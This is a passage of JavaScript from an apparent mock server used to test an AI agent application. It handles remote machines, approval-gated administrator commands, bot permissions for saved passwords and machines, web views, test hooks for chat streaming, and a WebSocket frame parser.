    if (Array.isArray(p.list)) state.machines = p.list.map(machineCopy);
    if (p.online) machineById(p.online.id).online = !!p.online.online;
    if (p.join) {
      const t = now();
      const id = `dev_${hex(6)}`;
      state.devices.push({ id, name: p.join.name, created_at: t, last_seen: t, current: false, kind: 'machine' });
      machinesState().push({
        id, name: p.join.name, os: p.join.os ?? 'linux x86_64', online: true, last_seen: t, paused: false, version: '0.1.0',
        sandbox: p.join.sandbox ?? (p.join.os?.startsWith('windows') ? 'off (no sandbox on Windows yet)' : 'on (namespaces + Landlock)'),
        sandbox_ok: p.join.sandbox_ok ?? !p.join.os?.startsWith('windows'), running: 0, preset: p.join.preset ?? 'look_only', home: p.join.home ?? '/home/me',
        scope: { folders: [], commands: false, ask: 'risky', timeout_secs: 300 }, recent: [],
      });
    }
    broadcast({ type: 'machines_changed' });
    return machinesState().map(machineCopy);
  },
});
const MACHINE_BUILD_OUTPUT = '   Compiling tessera-core v0.1.0 (/home/user/proj/crates/core)\n   Compiling tessera v0.1.0 (/home/user/proj/crates/cli)\n    Finished `dev` profile [unoptimized + debuginfo] target(s) in 6.42s';
async function scenarioMachines(t, text) {
  const target = machinesState().find((m) => new RegExp(`\\b${m.name}\\b`, 'i').test(text) && !m.paused && m.online);
  if (!target) {
    await t.step({
      thinking: 'They asked about their machines. List them with what each allows before doing anything.',
      text: 'Let me check which of your machines are available.',
      calls: [{ name: 'machines', args: { action: 'list' }, exec: { duration: 300, text: machinesState().map((m) => `${m.name}: ${m.paused ? 'paused' : m.online ? 'online' : 'offline'}`).join('\n') } }],
    });
    await t.step({ text: 'Desktop is online and can build in ~/proj. The MacBook is paused and nas is offline. Say the word and I\'ll run the build on Desktop.' });
    return;
  }
  const args = { machine: target.name, machine_id: target.id, action: 'run', command: 'cargo build', cwd: '~/proj' };
  const [r] = await t.step({
    thinking: `The build should run on ${target.name}, where the project lives. ${target.name} asks before every action, so this waits for approval.`,
    text: `I'll run the build on ${target.name}.`,
    calls: [{
      name: 'machines', args,
      approval: { summary: `on ${target.name}: cargo build`, reason: `${target.name} asks before every action`, more: `Runs a command on ${target.name} in ~/proj.\n${target.name} asks before every action.`, once: true, always: true },
      exec: { chunks: toChunks(MACHINE_BUILD_OUTPUT), duration: 600, details: { exit_code: 0, machine: target.id }, text: MACHINE_BUILD_OUTPUT },
    }],
  });
  await t.step({ text: r.denied ? `Understood, nothing ran on ${target.name}.` : `The build on ${target.name} finished cleanly in about 6 seconds.` });
}
SCENARIOS.unshift([/\bon (desktop|macbook|nas)\b|\bmy machines\b/i, scenarioMachines]);
/**
 * "… as administrator on Desktop" / "… with sudo on Desktop" (MachineScope.admin): where the machine allows
 * administrator commands, the agent just runs it (`run` with `admin: true`) and the approval card is the user's say
 * (tools/machines.rs: "as administrator (root, with sudo) … asks before every administrator command", even in YOLO
 * with `admin: "ask"`); where it doesn't, the tool refuses before asking and the agent says how to allow it or which
 * command to run, never "may I?" in prose.
 */
async function scenarioMachineAdmin(t, text) {
  const target = machinesState().find((m) => new RegExp(`\\b${m.name}\\b`, 'i').test(text) && !m.paused && m.online);
  if (!target) return scenarioMachines(t, text);
  const command = 'sudo systemctl restart bluetooth';
  const args = { machine: target.name, machine_id: target.id, action: 'run', command, cwd: '~', admin: true };
  const admin = target.scope?.admin ?? 'off';
  if (admin === 'off' || !target.scope?.commands) {
    const why = `Administrator commands are off on ${target.name}. Only the user can turn them on, on that computer (Settings → Devices → This computer → Administrator, or \`tessera node admin on\`). Otherwise give the user the exact command to run there.`;
    await t.step({
      thinking: `Restarting Bluetooth needs root on ${target.name}. Run it as administrator.`,
      text: `Restarting Bluetooth on ${target.name} as administrator.`,
      calls: [{ name: 'machines', args, exec: { duration: 200, is_error: true, text: why } }],
    });
    await t.step({ text: `Administrator commands are off on ${target.name}, so I can't do this one from here. Either turn on **Administrator** on ${target.name} (Settings → Devices → This computer, on that computer) and ask again, or run this there yourself:\n\n\`\`\`\n${command}\n\`\`\`` });
    return;
  }
  const [r] = await t.step({
    thinking: `The user asked for it and ${target.name} allows administrator commands: run it; the approval card is where they say yes.`,
    text: `Restarting Bluetooth on ${target.name} as administrator.`,
    calls: [{
      name: 'machines', args,
      ...(admin === 'ask' || target.scope.ask === 'always'
        ? { approval: { summary: `on ${target.name}: ${command}`, reason: 'Runs as administrator', more: `Runs outside the sandbox on ${target.name} in ~. The command runs as the machine user and may use sudo.\n${target.name} asks before every administrator command.`, once: true, always: true } }
        : {}),
      exec: { duration: 400, details: { exit_code: 0, machine: target.id }, text: '(no output) [exit 0 · 0.4s]' },
    }],
  });
  await t.step({ text: r.denied ? `Understood, nothing ran on ${target.name}.` : `Bluetooth on ${target.name} restarted.` });
}
SCENARIOS.unshift([/\b(as (administrator|root)|with sudo)\b.*\bon (desktop|macbook|nas)\b|\bon (desktop|macbook|nas)\b.*\b(as (administrator|root)|with sudo)\b/i, scenarioMachineAdmin]);
// ─── end of machines ─────────────────────────────────────────────────────────

// ─── the saved passwords a bot may use ───────────────────────────────────────
// `Bot.secrets { default, each: { [password name]: boolean } }`: which saved passwords open to any chat (bots: null)
// a bot may use (engine auth.rs `joins_open`); ones kept for certain bots follow their own list. `save_bot` keeps the
// stored one when an edit leaves it out; a new bot saved without it gets none ({ default: false, each: {} }); entries
// equal to the default are dropped; bots without the field (made before it) use all of them. Renaming a password
// moves bots' entries to the new name; deleting it drops them (each broadcasts `bot_updated`).
{
  const settle = (v) => {
    const def = v.default === true;
    const each = Object.fromEntries(Object.entries(v.each ?? {}).filter(([k, on]) => k && k.length <= 128 && typeof on === 'boolean' && on !== def).slice(0, 512));
    return { default: def, each };
  };
  const saveBot = handlers.save_bot;
  handlers.save_bot = (p, conn) => {
    const b = p?.bot ?? {};
    const before = b.id ? botById(String(b.id)) : null;
    const kept = before?.secrets;
    const sent = b.secrets && typeof b.secrets === 'object' && !Array.isArray(b.secrets) ? settle(b.secrets) : undefined;
    const bot = saveBot(p, conn);
    const secrets = sent ?? (before ? kept : { default: false, each: {} });
    if (secrets) bot.secrets = secrets;
    else delete bot.secrets;
    broadcast({ type: 'bot_updated', bot });
    return bot;
  };
  const follow = (from, to) => {
    for (const bot of state.bots) {
      if (!bot.secrets || !(from in bot.secrets.each)) continue;
      const on = bot.secrets.each[from];
      delete bot.secrets.each[from];
      if (to) bot.secrets.each[to] = on;
      broadcast({ type: 'bot_updated', bot });
    }
  };
  const saveSecretH = handlers.save_secret;
  handlers.save_secret = (p, conn) => {
    const out = saveSecretH(p, conn);
    if (out?.name && out.name !== String(p.name).trim()) follow(String(p.name).trim(), out.name);
    return out;
  };
  const deleteSecretH = handlers.delete_secret;
  handlers.delete_secret = (p, conn) => {
    const out = deleteSecretH(p, conn);
    follow(String(p.name), null);
    return out;
  };
}
// ─── end of the saved passwords a bot may use ────────────────────────────────

// ─── the machines a bot may use, and who wrote a message ─────────────────────
// `Bot.machines { default, each: { [machine id]: 'no_access' | 'read_only' | 'allowed' } }`: what a bot may do on
// each machine, never more than the machine allows (engine/machines.rs). `save_bot` keeps the stored one when an
// edit leaves it out; a new bot saved without it gets none ({ default: 'no_access', each: {} }); bots without the
// field (made before the setting) use each machine as it allows. In a bot's chat "build it on Desktop" is refused
// when the bot has no access there, or may only read.
// Authors of "user" entries that aren't the user's (engine.rs): a plain chat's agent asking a bot writes as
// `chat:<session id>`, a subagent's task as its bot or `chat:<parent id>`, a job run's instructions as `job:<id>`.
// `mock_session { title?, kind?, bot_id?, members?, entries: [{ kind: 'user' | 'assistant', text, author?, ago? (ms) }] }`
// → SessionInfo: a session holding these entries as a server stored them (tests: an older server's bot DM).
const MACHINE_ACCESS = ['no_access', 'read_only', 'allowed'];
/** What a bot may do on machine `id` before the machine's own say. */
function botMachineAccess(bot, id) {
  const m = bot?.machines;
  if (!m) return 'allowed';
  return m.each?.[id] ?? m.default ?? 'no_access';
}
{
  const accessOf = (v) => (MACHINE_ACCESS.includes(v) ? v : 'no_access');
  const saveBot = handlers.save_bot;
  handlers.save_bot = (p, conn) => {
    const b = p?.bot ?? {};
    const before = b.id ? botById(String(b.id)) : null;
    const kept = before?.machines;
    const sent = b.machines && typeof b.machines === 'object' && !Array.isArray(b.machines)
      ? {
        default: accessOf(b.machines.default),
        each: Object.fromEntries(Object.entries(b.machines.each ?? {}).filter(([k]) => k && k.length <= 128).slice(0, 64).map(([k, v]) => [k, accessOf(v)])),
      }
      : undefined;
    const bot = saveBot(p, conn);
    const machines = sent ?? (before ? kept : { default: 'no_access', each: {} });
    if (machines) bot.machines = machines;
    else delete bot.machines;
    broadcast({ type: 'bot_updated', bot });
    return bot;
  };
  const i = SCENARIOS.findIndex(([, fn]) => fn === scenarioMachines);
  SCENARIOS[i][1] = async (t, text, rec) => {
    const bot = sessionBot(rec);
    const target = machinesState().find((m) => new RegExp(`\\b${m.name}\\b`, 'i').test(text) && !m.paused && m.online);
    const level = bot && target ? botMachineAccess(bot, target.id) : 'allowed';
    if (level === 'allowed') return scenarioMachines(t, text, rec);
    const why = level === 'no_access'
      ? `${target.name}: @${bot.handle} has no access to it. The user can give it access in the bot's settings (Machines); continue without it.`
      : `${target.name}: this bot may only read files and list folders there; commands and changes need more access, which the user can give in the bot's settings (Machines).`;
    await t.step({
      thinking: `The build belongs on ${target.name}.`,
      text: `I'll run the build on ${target.name}.`,
      calls: [{ name: 'machines', args: { machine: target.name, action: 'run', command: 'cargo build', cwd: '~/proj' }, exec: { duration: 200, is_error: true, text: why } }],
    });
    await t.step({
      text: level === 'no_access'
        ? `I can't use ${target.name}: I have no access to it. You can give me access in my settings, under Machines.`
        : `I may only read files on ${target.name}, so I can't run the build there. You can give me more access in my settings, under Machines.`,
    });
  };
  handlers.mock_session = (p = {}) => {
    const rec = createSession({ kind: p.kind ?? 'chat', title: String(p.title ?? ''), bot_id: p.bot_id, members: p.members ?? [] });
    rec.legacyHistory = !!p.legacy_history;
    if (p.model) { rec.info.model = modelRef(p.model); rec.info.context.window = windowFor(rec.info.model); }
    for (const e of p.entries ?? []) {
      const content = [{ type: 'text', text: String(e.text ?? '') }];
      const more = { ...(e.author ? { author: e.author } : {}), ...(e.ago ? { ts: now() - e.ago } : {}) };
      addEntry(rec, e.kind === 'assistant'
        ? { kind: 'assistant', content, model: { ...rec.info.model }, usage: zeroUsage(), stop: 'stop', ...more }
        : { kind: 'user', content, ...more });
    }
    // Its last turn ended with the last of them.
    rec.info.updated_at = Math.max(rec.info.updated_at, rec.entries.at(-1)?.ts ?? 0);
    rec.info.preview = computePreview(rec.entries);
    // How long the chat is, whatever its entries here come to.
    if (p.tokens) { rec.mockTokens = p.tokens; rec.info.context.tokens = p.tokens; rec.info.context.source = 'reported'; }
    if (p.compactions) rec.info.context.compactions = p.compactions;
    if (p.fit_delay != null) state.fitDelay = p.fit_delay;
    if (p.fit_took != null) state.fitTook = p.fit_took;
    emitSession(rec);
    return rec.info;
  };
}

// ─── web views on a machine ─────────────────────────────────────────────────
// A web view (`url` board) runs on the machine of the device that made it, when that device is a machine with
// "Web views here" (`scope.webviews`) that is online and not paused: the board gets `host` (the machine's id).
// `browser_to_server { board_id }` → Whiteboard: the board moves to the server (no `host`, version + 1).
// Attaching to a board whose machine can't show it fails with the reason. `mock_machines { me: { name,
// webviews?, online? } }` turns the calling device into a machine (tests); `mock_web_host { board_id, host }`
// sets a board's host directly. `browser_show_on_screen { board_id, show? = true }` → null (engine
// `Browsers::show_on_screen`): a web view on the server can't ("…has no screen to show it on…"); one on a
// machine that can't show it fails with machineDown's reason; otherwise the board is "on screen" (its frames
// stop) until `show: false` (or `mock_screen_closed { board_id }`, the user closing the window there).
function webMachine(id) {
  const m = id && machinesState().find((x) => x.id === id);
  return m && m.online && !m.paused && m.scope.webviews ? m : null;
}
function machineDown(id) {
  const m = machinesState().find((x) => x.id === id);
  if (!m) return 'that machine isn\'t known here any more';
  if (!m.online) return `${m.name} is offline`;
  if (m.paused) return `${m.name} is paused; it can be resumed in Settings → Devices`;
  if (!m.scope.webviews) return `web views are off on ${m.name}; only that computer can turn them on`;
  return null;
}
{
  const createBoard = handlers.create_board;
  const attach = handlers.browser_attach;
  const mockMachines = handlers.mock_machines;
  Object.assign(handlers, {
    create_board(p, conn) {
      const b = createBoard(p, conn);
      const m = b.content?.type === 'url' && b.version === 1 && !b.host ? webMachine(conn?.deviceId) : null;
      if (!m) return b;
      const placed = { ...b, host: m.id };
      state.boards.set(b.id, placed);
      broadcast({ type: 'board_updated', board: placed });
      return placed;
    },
    browser_to_server(p) {
      const id = String(need(p, 'board_id'));
      const b = state.boards.get(id);
      if (!b) throw notFound('that web view is gone');
      if (!b.host) return b;
      const moved = { ...b, version: b.version + 1, updated_at: now() };
      delete moved.host;
      state.boards.set(id, moved);
      BROWSER.attached.delete(id);
      broadcast({ type: 'board_updated', board: moved });
      return moved;
    },
    browser_show_on_screen(p) {
      const id = String(need(p, 'board_id'));
      const b = state.boards.get(id);
      if (!b) throw notFound('that web view is gone');
      if (!b.host) throw badRequest('this web view runs on the server, which has no screen to show it on. Open the page in your own browser instead (sign-ins there stay in that browser), or open web views on one of your computers (Web views here)');
      const down = machineDown(b.host);
      if (down) throw badRequest(down);
      state.onScreen ??= new Set();
      if (p.show === false) {
        state.onScreen.delete(id);
        pushFrame(id);
      } else state.onScreen.add(id);
      return null;
    },
    mock_browser_check(p) {
      const t = BROWSER.tabs.get(String(need(p, 'board_id')));
      if (!t) throw notFound('no tab for that board');
      t.check = !!p.check;
      tabChanged(t);
      return tabInfo(t);
    },
    mock_screen_closed(p) {
      const id = String(need(p, 'board_id'));
      state.onScreen?.delete(id);
      pushFrame(id);
      return null;
    },
    browser_attach(p, conn) {
      const b = state.boards.get(String(p.board_id ?? ''));
      const down = b?.host ? machineDown(b.host) : null;
      if (down) throw badRequest(down);
      if (state.noBrowser && !b?.host) throw badRequest("this server has no browser yet. Run Tessera's installer on it again (it downloads one, no sudo needed), or install Google Chrome or Chromium on it."); // browser/mod.rs NO_BROWSER
      return attach(p, conn);
    },
    mock_no_browser(p) { // a server without a browser for web views (or with one again)
      state.noBrowser = p.off !== false;
      return null;
    },
    mock_machines(p = {}, conn) {
      if (p.me && conn) {
        const t = now();
        const id = conn.deviceId;
        state.machines = machinesState().filter((x) => x.id !== id);
        state.machines.push({
          id, name: String(p.me.name ?? 'Desktop'), os: 'linux x86_64', online: p.me.online !== false, last_seen: t, paused: false, version: '0.1.0',
          sandbox: 'on (namespaces + Landlock)', sandbox_ok: true, running: 0, preset: 'full_access', home: HOME,
          scope: { folders: [{ path: HOME, write: true }], commands: true, ask: 'risky', timeout_secs: 300, ...(p.me.webviews === false ? {} : { webviews: true }) },
          recent: [],
        });
      }
      return mockMachines(p, conn);
    },
    mock_web_host(p) {
      const id = String(need(p, 'board_id'));
      const b = state.boards.get(id);
      if (!b) throw notFound(`no whiteboard \`${id}\``);
      const next = { ...b, version: b.version + 1 };
      if (p.host) next.host = String(p.host);
      else delete next.host;
      state.boards.set(id, next);
      broadcast({ type: 'board_updated', board: next });
      return next;
    },
  });
}
// ─── end of web views on a machine ───────────────────────────────────────────

// ─── a status line that never sticks ─────────────────────────────────────────
// `mock_composer { mute?: { session_id, on }, slow_snapshots?: ms, resync?: true, stall?: session_id }` (tests):
// - mute: that chat's events reach no one (lost on the way) until unmuted;
// - slow_snapshots: `get_session` answers this many ms late, with the state from when it was asked (a
//   snapshot crossing paths with a turn's last events);
// - resync: every client hears `resync` (the server dropped events for it);
// - stall: a turn starts (the status line stays quiet: no text) and is over on the server without anyone hearing it end.
// - hold_step / release_step: a turn whose step goes on until it is released; `writing`: that step has begun its
//   answer with this text, so a message is read in its place only when the user wants it read now.
// - work: { session_id, on }: a turn that is long at one thing (`on`: command, thought, words, job, question, approval,
//   ask (long words, then an approval), asks (then two, one after the other) or helpers), then does two short steps and reports, so that a
//   message sent meanwhile finds it there and it goes on after that.
// Returns { muted, slow_snapshots }. `/__mock/reset` clears it all.
async function longWork(turn, on) {
  const claude = turn.rec.info.model.provider === 'claude-code';
  const sh = (command, description, ms, line) => ({ name: claude ? 'Bash' : 'bash', args: { command, ...(claude && { description }) },
    exec: { chunks: Array.from({ length: Math.ceil(ms / 250) }, (_, i) => [`${line} ${i + 1}\n`, 250]), details: { exit_code: 0 } } });
  const build = (ms) => sh('make all', 'Build everything', ms, 'built module');
  const pages = 'The build takes the modules in the order of their needs, and each one is checked before the next begins. ';
  const [install, linker] = ['compiler', 'linker'].map((what) => ({ ...sh(`make install-${what}`, `Install the ${what}`, 700, 'installed'),
    approval: { always: true, summary: `make install-${what}`, reason: 'Changes programs on this computer' } }));
  await turn.step({
    command: { text: 'Building everything first.', calls: [build(40_000)] },
    thought: { thinking: pages.repeat(40), pace: { think: 100, text: 100 }, text: 'The order is clear.', calls: [build(700)] },
    words: { text: pages.repeat(12), pace: { think: 100, text: 100 }, calls: [build(700)] },
    job: { text: 'The build runs in the background.', calls: [{ name: 'job', args: { action: 'wait', id: 'job-7k2m' }, exec: { duration: 40_000, text: 'job-7k2m finished.' } }] },
    approval: { text: 'The build needs a newer compiler.', calls: [install, build(700)] },
    ask: { text: pages.repeat(6), pace: { think: 100, text: 100 }, calls: [install] },
    asks: { text: pages.repeat(6), pace: { think: 100, text: 100 }, calls: [install, linker] },
    question: { text: 'One question first:', calls: [{ name: 'whiteboard', args: { action: 'ask', prompt: 'Build for Windows too?', input: 'confirm' }, exec: { duration: 200, run: async (t) => {
      const answer = await askBoard(turn.sid, { prompt: 'Build for Windows too?', input: { type: 'confirm' } }, t);
      return answer === WROTE ? { text: REPLIED_IN_CHAT, gave_way: true } : { text: answerText({ type: 'confirm' }, answer, turn.sid) };
    } } }] },
    helpers: { text: 'Two helpers read the change log meanwhile.', calls: [{ name: 'agent', args: { wait: true, tasks: SUBTASKS.slice(0, 2).map(({ name, prompt }) => ({ name, prompt, readonly: true })) },
      exec: { duration: 250, run: (t, call, rt) => runForeground(t, rt, SUBTASKS.slice(0, 2), CHILD_PROFILES) } }] },
  }[on]);
  // In one piece, its call right behind it: words that wait for one are taken for the answer (Transcript.tsx `ready`).
  const pace = { chunk: [400, 400], delay: [20, 30] };
  await turn.step({ text: 'Now the tests.', pace, calls: [sh('make test', 'Run the tests', 3000, 'passed')] });
  await turn.step({ text: 'Reading what the tests wrote.', pace, calls: [{ name: claude ? 'Read' : 'read', args: { [claude ? 'file_path' : 'path']: 'build/report.txt' }, exec: { duration: 1500, text: 'All tests passed.' } }] });
  await turn.step({ text: `All of it builds and every test passes. ${pages}Nothing is left to do, and the report is in build/report.txt.` });
}
const composerMock = () => (state.composer ??= { muted: new Set(), delay: 0 });
{
  const deliver = broadcast;
  broadcast = (event) => {
    const sid = event?.session_id ?? (event?.type === 'session_updated' ? event.session?.id : undefined);
    if (sid && state.composer?.muted.has(sid)) return;
    deliver(event);
  };
  for (const method of ['get_session', 'get_session_page']) {
    const getSession = handlers[method];
    handlers[method] = (p, conn) => {
      let snap = getSession(p, conn);
      if (conn?.picturesApart) snap = { ...snap, entries: snap.entries.map((e) => tellOfPictures(snap.info.id, e)) };
      const delay = state.composer?.delay ?? 0;
      if (!delay) return snap;
      const then = JSON.parse(JSON.stringify(snap));
      return new Promise((resolve) => later(delay, () => resolve(then)));
    };
  }
}
Object.assign(handlers, {
  // The tests start or finish commands independently of a chat's turns.
  mock_background_jobs(p) {
    if (!Number.isSafeInteger(p.count) || p.count < 0 || p.count > 0xffffffff) throw badRequest('Expected a background job count');
    setBackgroundJobs(getRec(p), p.count);
    return null;
  },
  /**
   * Commands that go on in the background by themselves: `start: { what, output, parts, code, waits, ago }` puts one with
   * its turn into the chat, `print` and `end: { code, by }` go on with the last one (or `call_id`). Returns its call.
   */
  mock_command({ start, print, end, call_id, ...p }) {
    const rec = getRec(p);
    if (start) {
      const id = call_id ?? `call_${hex(6)}`, args = { command: start.command ?? 'npm run build', ...(start.what && { description: start.what }), background: true };
      if (start.ask) addEntry(rec, { kind: 'user', content: [{ type: 'text', text: start.ask }] });
      addEntry(rec, { kind: 'assistant', content: [{ type: 'tool_call', id, name: start.name ?? 'bash', arguments: args }], model: rec.info.model, usage: null, stop: 'tool_use', error: null });
      addEntry(rec, { kind: 'tool_result', call_id: id, tool: start.name ?? 'bash', content: [{ type: 'text', text: `Started background job \`job-${hex(4)}\` (running). First output:\n${start.output ?? ''}\nUse \`job\` with id="job" to read output, wait, or kill.` }], is_error: false, details: { job_id: `job-${hex(4)}`, background: true } });
      if (start.answer !== '') addEntry(rec, { kind: 'assistant', content: [{ type: 'text', text: start.answer ?? 'It runs in the background.' }], model: rec.info.model, usage: null, stop: 'stop', error: null });
      goesOn(rec, { id, args }, { since: now() - (start.ago ?? 0), output: start.output, parts: start.parts, code: start.code, waits: start.waits });
      return id;
    }
    const id = call_id ?? [...rec.commands?.keys() ?? []].at(-1);
    if (print) printOn(rec, id, print);
    if (end) endCommand(rec, id, end);
    return id ?? null;
  },
  mock_composer(p = {}) {
    const c = composerMock();
    if (p.mute) {
      const id = getRec({ session_id: p.mute.session_id }).info.id;
      if (p.mute.on) c.muted.add(id);
      else c.muted.delete(id);
    }
    if (typeof p.slow_snapshots === 'number') c.delay = Math.max(0, Math.min(20_000, p.slow_snapshots));
    if (typeof p.legacy_queue === 'boolean') c.legacy_queue = p.legacy_queue;
    if (p.resync) broadcast({ type: 'resync' });
    if (p.hold_step) {
      const rec = getRec({ session_id: p.hold_step });
      if (rec.turn) throw badRequest('that chat is busy');
      rec.holdStep = true;
      beginTurn(rec, [{type: 'text', text: 'Check the build'}], { scenario: async (turn) => {
        if (p.writing) {
          broadcast({ type: 'stream_started', session_id: rec.info.id, model: turn.model });
          turn.phase = 'stream';
          await turn.streamText('text', 0, p.writing, { chunk: [12, 24], delay: [15, 25] });
        }
        while (rec.holdStep && !(p.writing && turn.cutsIn(true))) await turn.sleep(75);
        if (p.writing) return turn.cutShort({ text: 'The build passed.' });
        await turn.step({ text: 'The build passed.' });
      }});
    }
    if (p.work) {
      const rec = getRec({ session_id: p.work.session_id }), on = p.work.on ?? 'command';
      if (rec.turn) throw badRequest('that chat is busy');
      beginTurn(rec, [{ type: 'text', text: 'Build all of it, run the tests and tell me how it went.' }], { scenario: (turn) => longWork(turn, on) });
    }
    if (p.release_step) getRec({ session_id: p.release_step }).holdStep = false;
    if (p.stall) {
      const rec = getRec({ session_id: p.stall });
      if (rec.turn || rec.info.status !== 'idle') throw badRequest('that chat is busy');
      setStatus(rec, 'running');
      broadcast({ type: 'stream_started', session_id: rec.info.id, model: rec.info.model });
      rec.info.status = 'idle'; // over, and nobody was told
    }
    return { muted: [...c.muted], slow_snapshots: c.delay };
  },
});
// ─── end of a status line that never sticks ──────────────────────────────────

// ─── what the agent said never vanishes ──────────────────────────────────────
// `mock_state { session_id, … }` (tests): what the engine knows of a chat at this moment, without playing what leads
// there: `status`, `waiting` (with `retry_at`, or `limitUntil` when it is a limit), `local_model_wait`, `helper_queued`,
// `wake` ({ words, until? }: the chat goes on by itself). null takes one away. What it says of itself follows (`tellNow`),
// or is `says` (SessionInfo.now), for a state that nothing in the chat leads to.
// `mock_harness { narrate: session_id, gap?: ms }` (tests) plays a turn whose words sit between its tool
// calls, as GPT-style models write them, with a subagent's report and a notice arriving mid-turn; each
// step `gap` ms (default 400) apart. `{ compacting: session_id, after: ms, for: ms }`: the chat works
// `after` ms, compacts `for` ms, then goes idle. Returns { ok: true } at once; the turn plays out after.
Object.assign(handlers, {
  mock_state({ session_id, status, ...facts }) {
    const rec = getRec({ session_id });
    for (const [name, value] of Object.entries(facts)) {
      const at = ['wake', 'limitUntil', 'says'].includes(name) ? rec : rec.info;
      if (value == null) delete at[name];
      else at[name] = value;
    }
    if (status) setStatus(rec, status);
    else emitSession(rec);
    return rec.info;
  },
  mock_harness(p = {}) {
    const gap = Math.max(50, Math.min(5000, p.gap ?? 400));
    if (p.compacting) {
      const rec = getRec({ session_id: p.compacting });
      if (rec.turn || rec.info.status !== 'idle') throw badRequest('that chat is busy');
      setStatus(rec, 'running');
      later(Math.max(0, p.after ?? 3000), () => {
        setStatus(rec, 'compacting');
        later(Math.max(0, p.for ?? 2000), () => setStatus(rec, 'idle'));
      });
      return { ok: true };
    }
    if (!p.narrate) throw badRequest('narrate or compacting');
    const rec = getRec({ session_id: p.narrate });
    if (rec.turn || rec.info.status !== 'idle') throw badRequest('that chat is busy');
    const sid = rec.info.id;
    const model = rec.info.model;
    const usage = zeroUsage();
    let n = 0;
    const call = (name, args) => ({ type: 'tool_call', id: `call_h${hex(4)}_${++n}`, name, arguments: args });
    /** Stream `text` then `calls`, then commit them as one assistant entry and run the calls. */
    const reply = (text, calls, stop) => {
      broadcast({ type: 'stream_started', session_id: sid, model });
      let i = 0;
      if (text) {
        for (const w of text.match(/\S+\s*/g)) broadcast({ type: 'stream_delta', session_id: sid, delta: { part: 'text', index: 0, text: w } });
        i = 1;
      }
      for (const c of calls) broadcast({ type: 'stream_delta', session_id: sid, delta: { part: 'tool_call', index: i++, id: c.id, name: c.name, arguments: JSON.stringify(c.arguments) } });
      broadcast({ type: 'stream_ended', session_id: sid });
      addEntry(rec, { kind: 'assistant', content: [...(text ? [{ type: 'text', text }] : []), ...calls], model, usage, stop: stop ?? (calls.length ? 'tool_use' : 'stop') });
      for (const c of calls) broadcast({ type: 'tool_started', session_id: sid, call_id: c.id, name: c.name });
    };
    const results = (calls, out = 'ok') => {
      for (const c of calls) addEntry(rec, { kind: 'tool_result', call_id: c.id, tool: c.name, content: [{ type: 'text', text: out }], is_error: false });
    };
    const a = [call('read', { path: 'src/parse.rs' })];
    const b = [call('bash', { command: 'cargo test parse' }), call('grep', { pattern: 'parse_line', path: 'src' })];
    const c = [call('edit', { path: 'src/parse.rs', replace: [] }), call('bash', { command: 'cargo test' })];
    const steps = [
      // A turn starts with a message: without one the chat's last answer would count as this turn's.
      () => { addEntry(rec, { kind: 'user', content: [{ type: 'text', text: 'The parser drops the last line of some files. Find out why and fix it.' }] }); setStatus(rec, 'running'); },
      () => reply('Found it: the parser skips the last line when the file has no trailing newline.', a),
      () => results(a, 'fn parse_line(…)'),
      () => reply('', b),
      () => results(b),
      () => addEntry(rec, { kind: 'user', content: [{ type: 'text', text: '[Report from subagent "callers" · 3 steps · 1 min · session ses_9a8b7c6d5e4f]\n\nNo other callers depend on the old behaviour.' }], author: 'subagent:ses_9a8b7c6d5e4f' }),
      () => reply('Fixed the off-by-one; all 14 parser tests pass now.', c),
      () => results(c, 'test result: ok. 14 passed'),
      () => reply('Done: the parser keeps the last line.', []),
      () => setStatus(rec, 'idle'),
    ];
    steps.forEach((f, i) => later(gap * (i + 1), f));
    return { ok: true };
  },
});
// ─── end of what the agent said never vanishes ───────────────────────────────

// ─── WebSocket (RFC 6455, server side) ──────────────────────────────────────
let connCounter = 0;
class WsConn {
  constructor(socket, { token, deviceId }) {
    this.id = ++connCounter;
    this.socket = socket;
    this.token = token;
    this.deviceId = deviceId;
    this.client = '';
    this.buf = Buffer.alloc(0);
    this.fragOpcode = 0;
    this.frags = [];
    this.fragSize = 0;
    this.closeSent = false;
    this.dead = false;
    socket.setNoDelay(true);
    socket.on('data', (chunk) => {
      this.onData(chunk);
      if (!state.reads) return;
      socket.pause();
      setTimeout(() => socket.resume(), chunk.length * 1000 / state.reads);
    });
    socket.on('end', () => { socket.end(); this.cleanup(); });
    socket.on('close', () => this.cleanup());
    socket.on('error', () => this.cleanup());
    this.pingTimer = setInterval(() => this.writeFrame(0x9, Buffer.alloc(0)), 30_000);
  }
  onData(chunk) {
    if (this.dead) return;
    this.buf = this.buf.length ? Buffer.concat([this.buf, chunk]) : chunk;
    while (!this.dead && this.parseFrame());
  }
  /** Parses one complete frame from the buffer; false when more bytes are needed. */
  parseFrame() {
    const b = this.buf;
    if (b.length < 2) return false;
    const fin = (b[0] & 0x80) !== 0;
    const rsv = b[0] & 0x70;
    const opcode = b[0] & 0x0f;
    const masked = (b[1] & 0x80) !== 0;
    let len = b[1] & 0x7f;
    let off = 2;
    if (len === 126) {
      if (b.length < 4) return false;
      len = b.readUInt16BE(2); off = 4;
    } else if (len === 127) {
      if (b.length < 10) return false;
      const big = b.readBigUInt64BE(2);
      if (big > BigInt(MAX_MESSAGE)) return this.fail(1009, 'message too big');
      len = Number(big); off = 10;
    }
    if (rsv) return this.fail(1002, 'unexpected RSV bits');
    if (!masked) return this.fail(1002, 'client frames must be masked');
    if (b.length < off + 4 + len) return false;
    const mask = b.subarray(off, off + 4);
    const payload = Buffer.from(b.subarray(off + 4, off + 4 + len));
    for (let i = 0; i < payload.length; i++) payload[i] ^= mask[i & 3];
    this.buf = b.subarray(off + 4 + len);
    this.onFrame(fin, opcode, payload);
    return true;
  }
  onFrame(fin, opcode, payload) {
    if (opcode >= 0x8) {
      if (!fin || payload.length > 125) return this.fail(1002, 'bad control frame');
      if (opcode === 0x8) { // close: echo the status code, then end
        if (!this.closeSent) {
          const code = payload.length >= 2 ? payload.readUInt16BE(0) : 0;
          this.writeFrame(0x8, code && code !== 1005 && code !== 1006 ? payload.subarray(0, 2) : Buffer.alloc(0));
          this.closeSent = true;
        }
        this.socket.end();
        this.cleanup();
      } else if (opcode === 0x9) {
        this.writeFrame(0xa, payload); // pong
      } else if (opcode !== 0xa) {
        this.fail(1002, 'unknown control opcode');
      }
      return;
    }
    if (opcode === 0x0) {
      if (!this.fragOpcode) return this.fail(1002, 'unexpected continuation frame');
    } else if (opcode === 0x1 || opcode === 0x2) {
      if (this.fragOpcode) return this.fail(1002, 'expected continuation frame');
      this.fragOpcode = opcode;
    } else {
      return this.fail(1002, 'unknown opcode');
    }
    this.frags.push(payload);
    this.fragSize += payload.length;
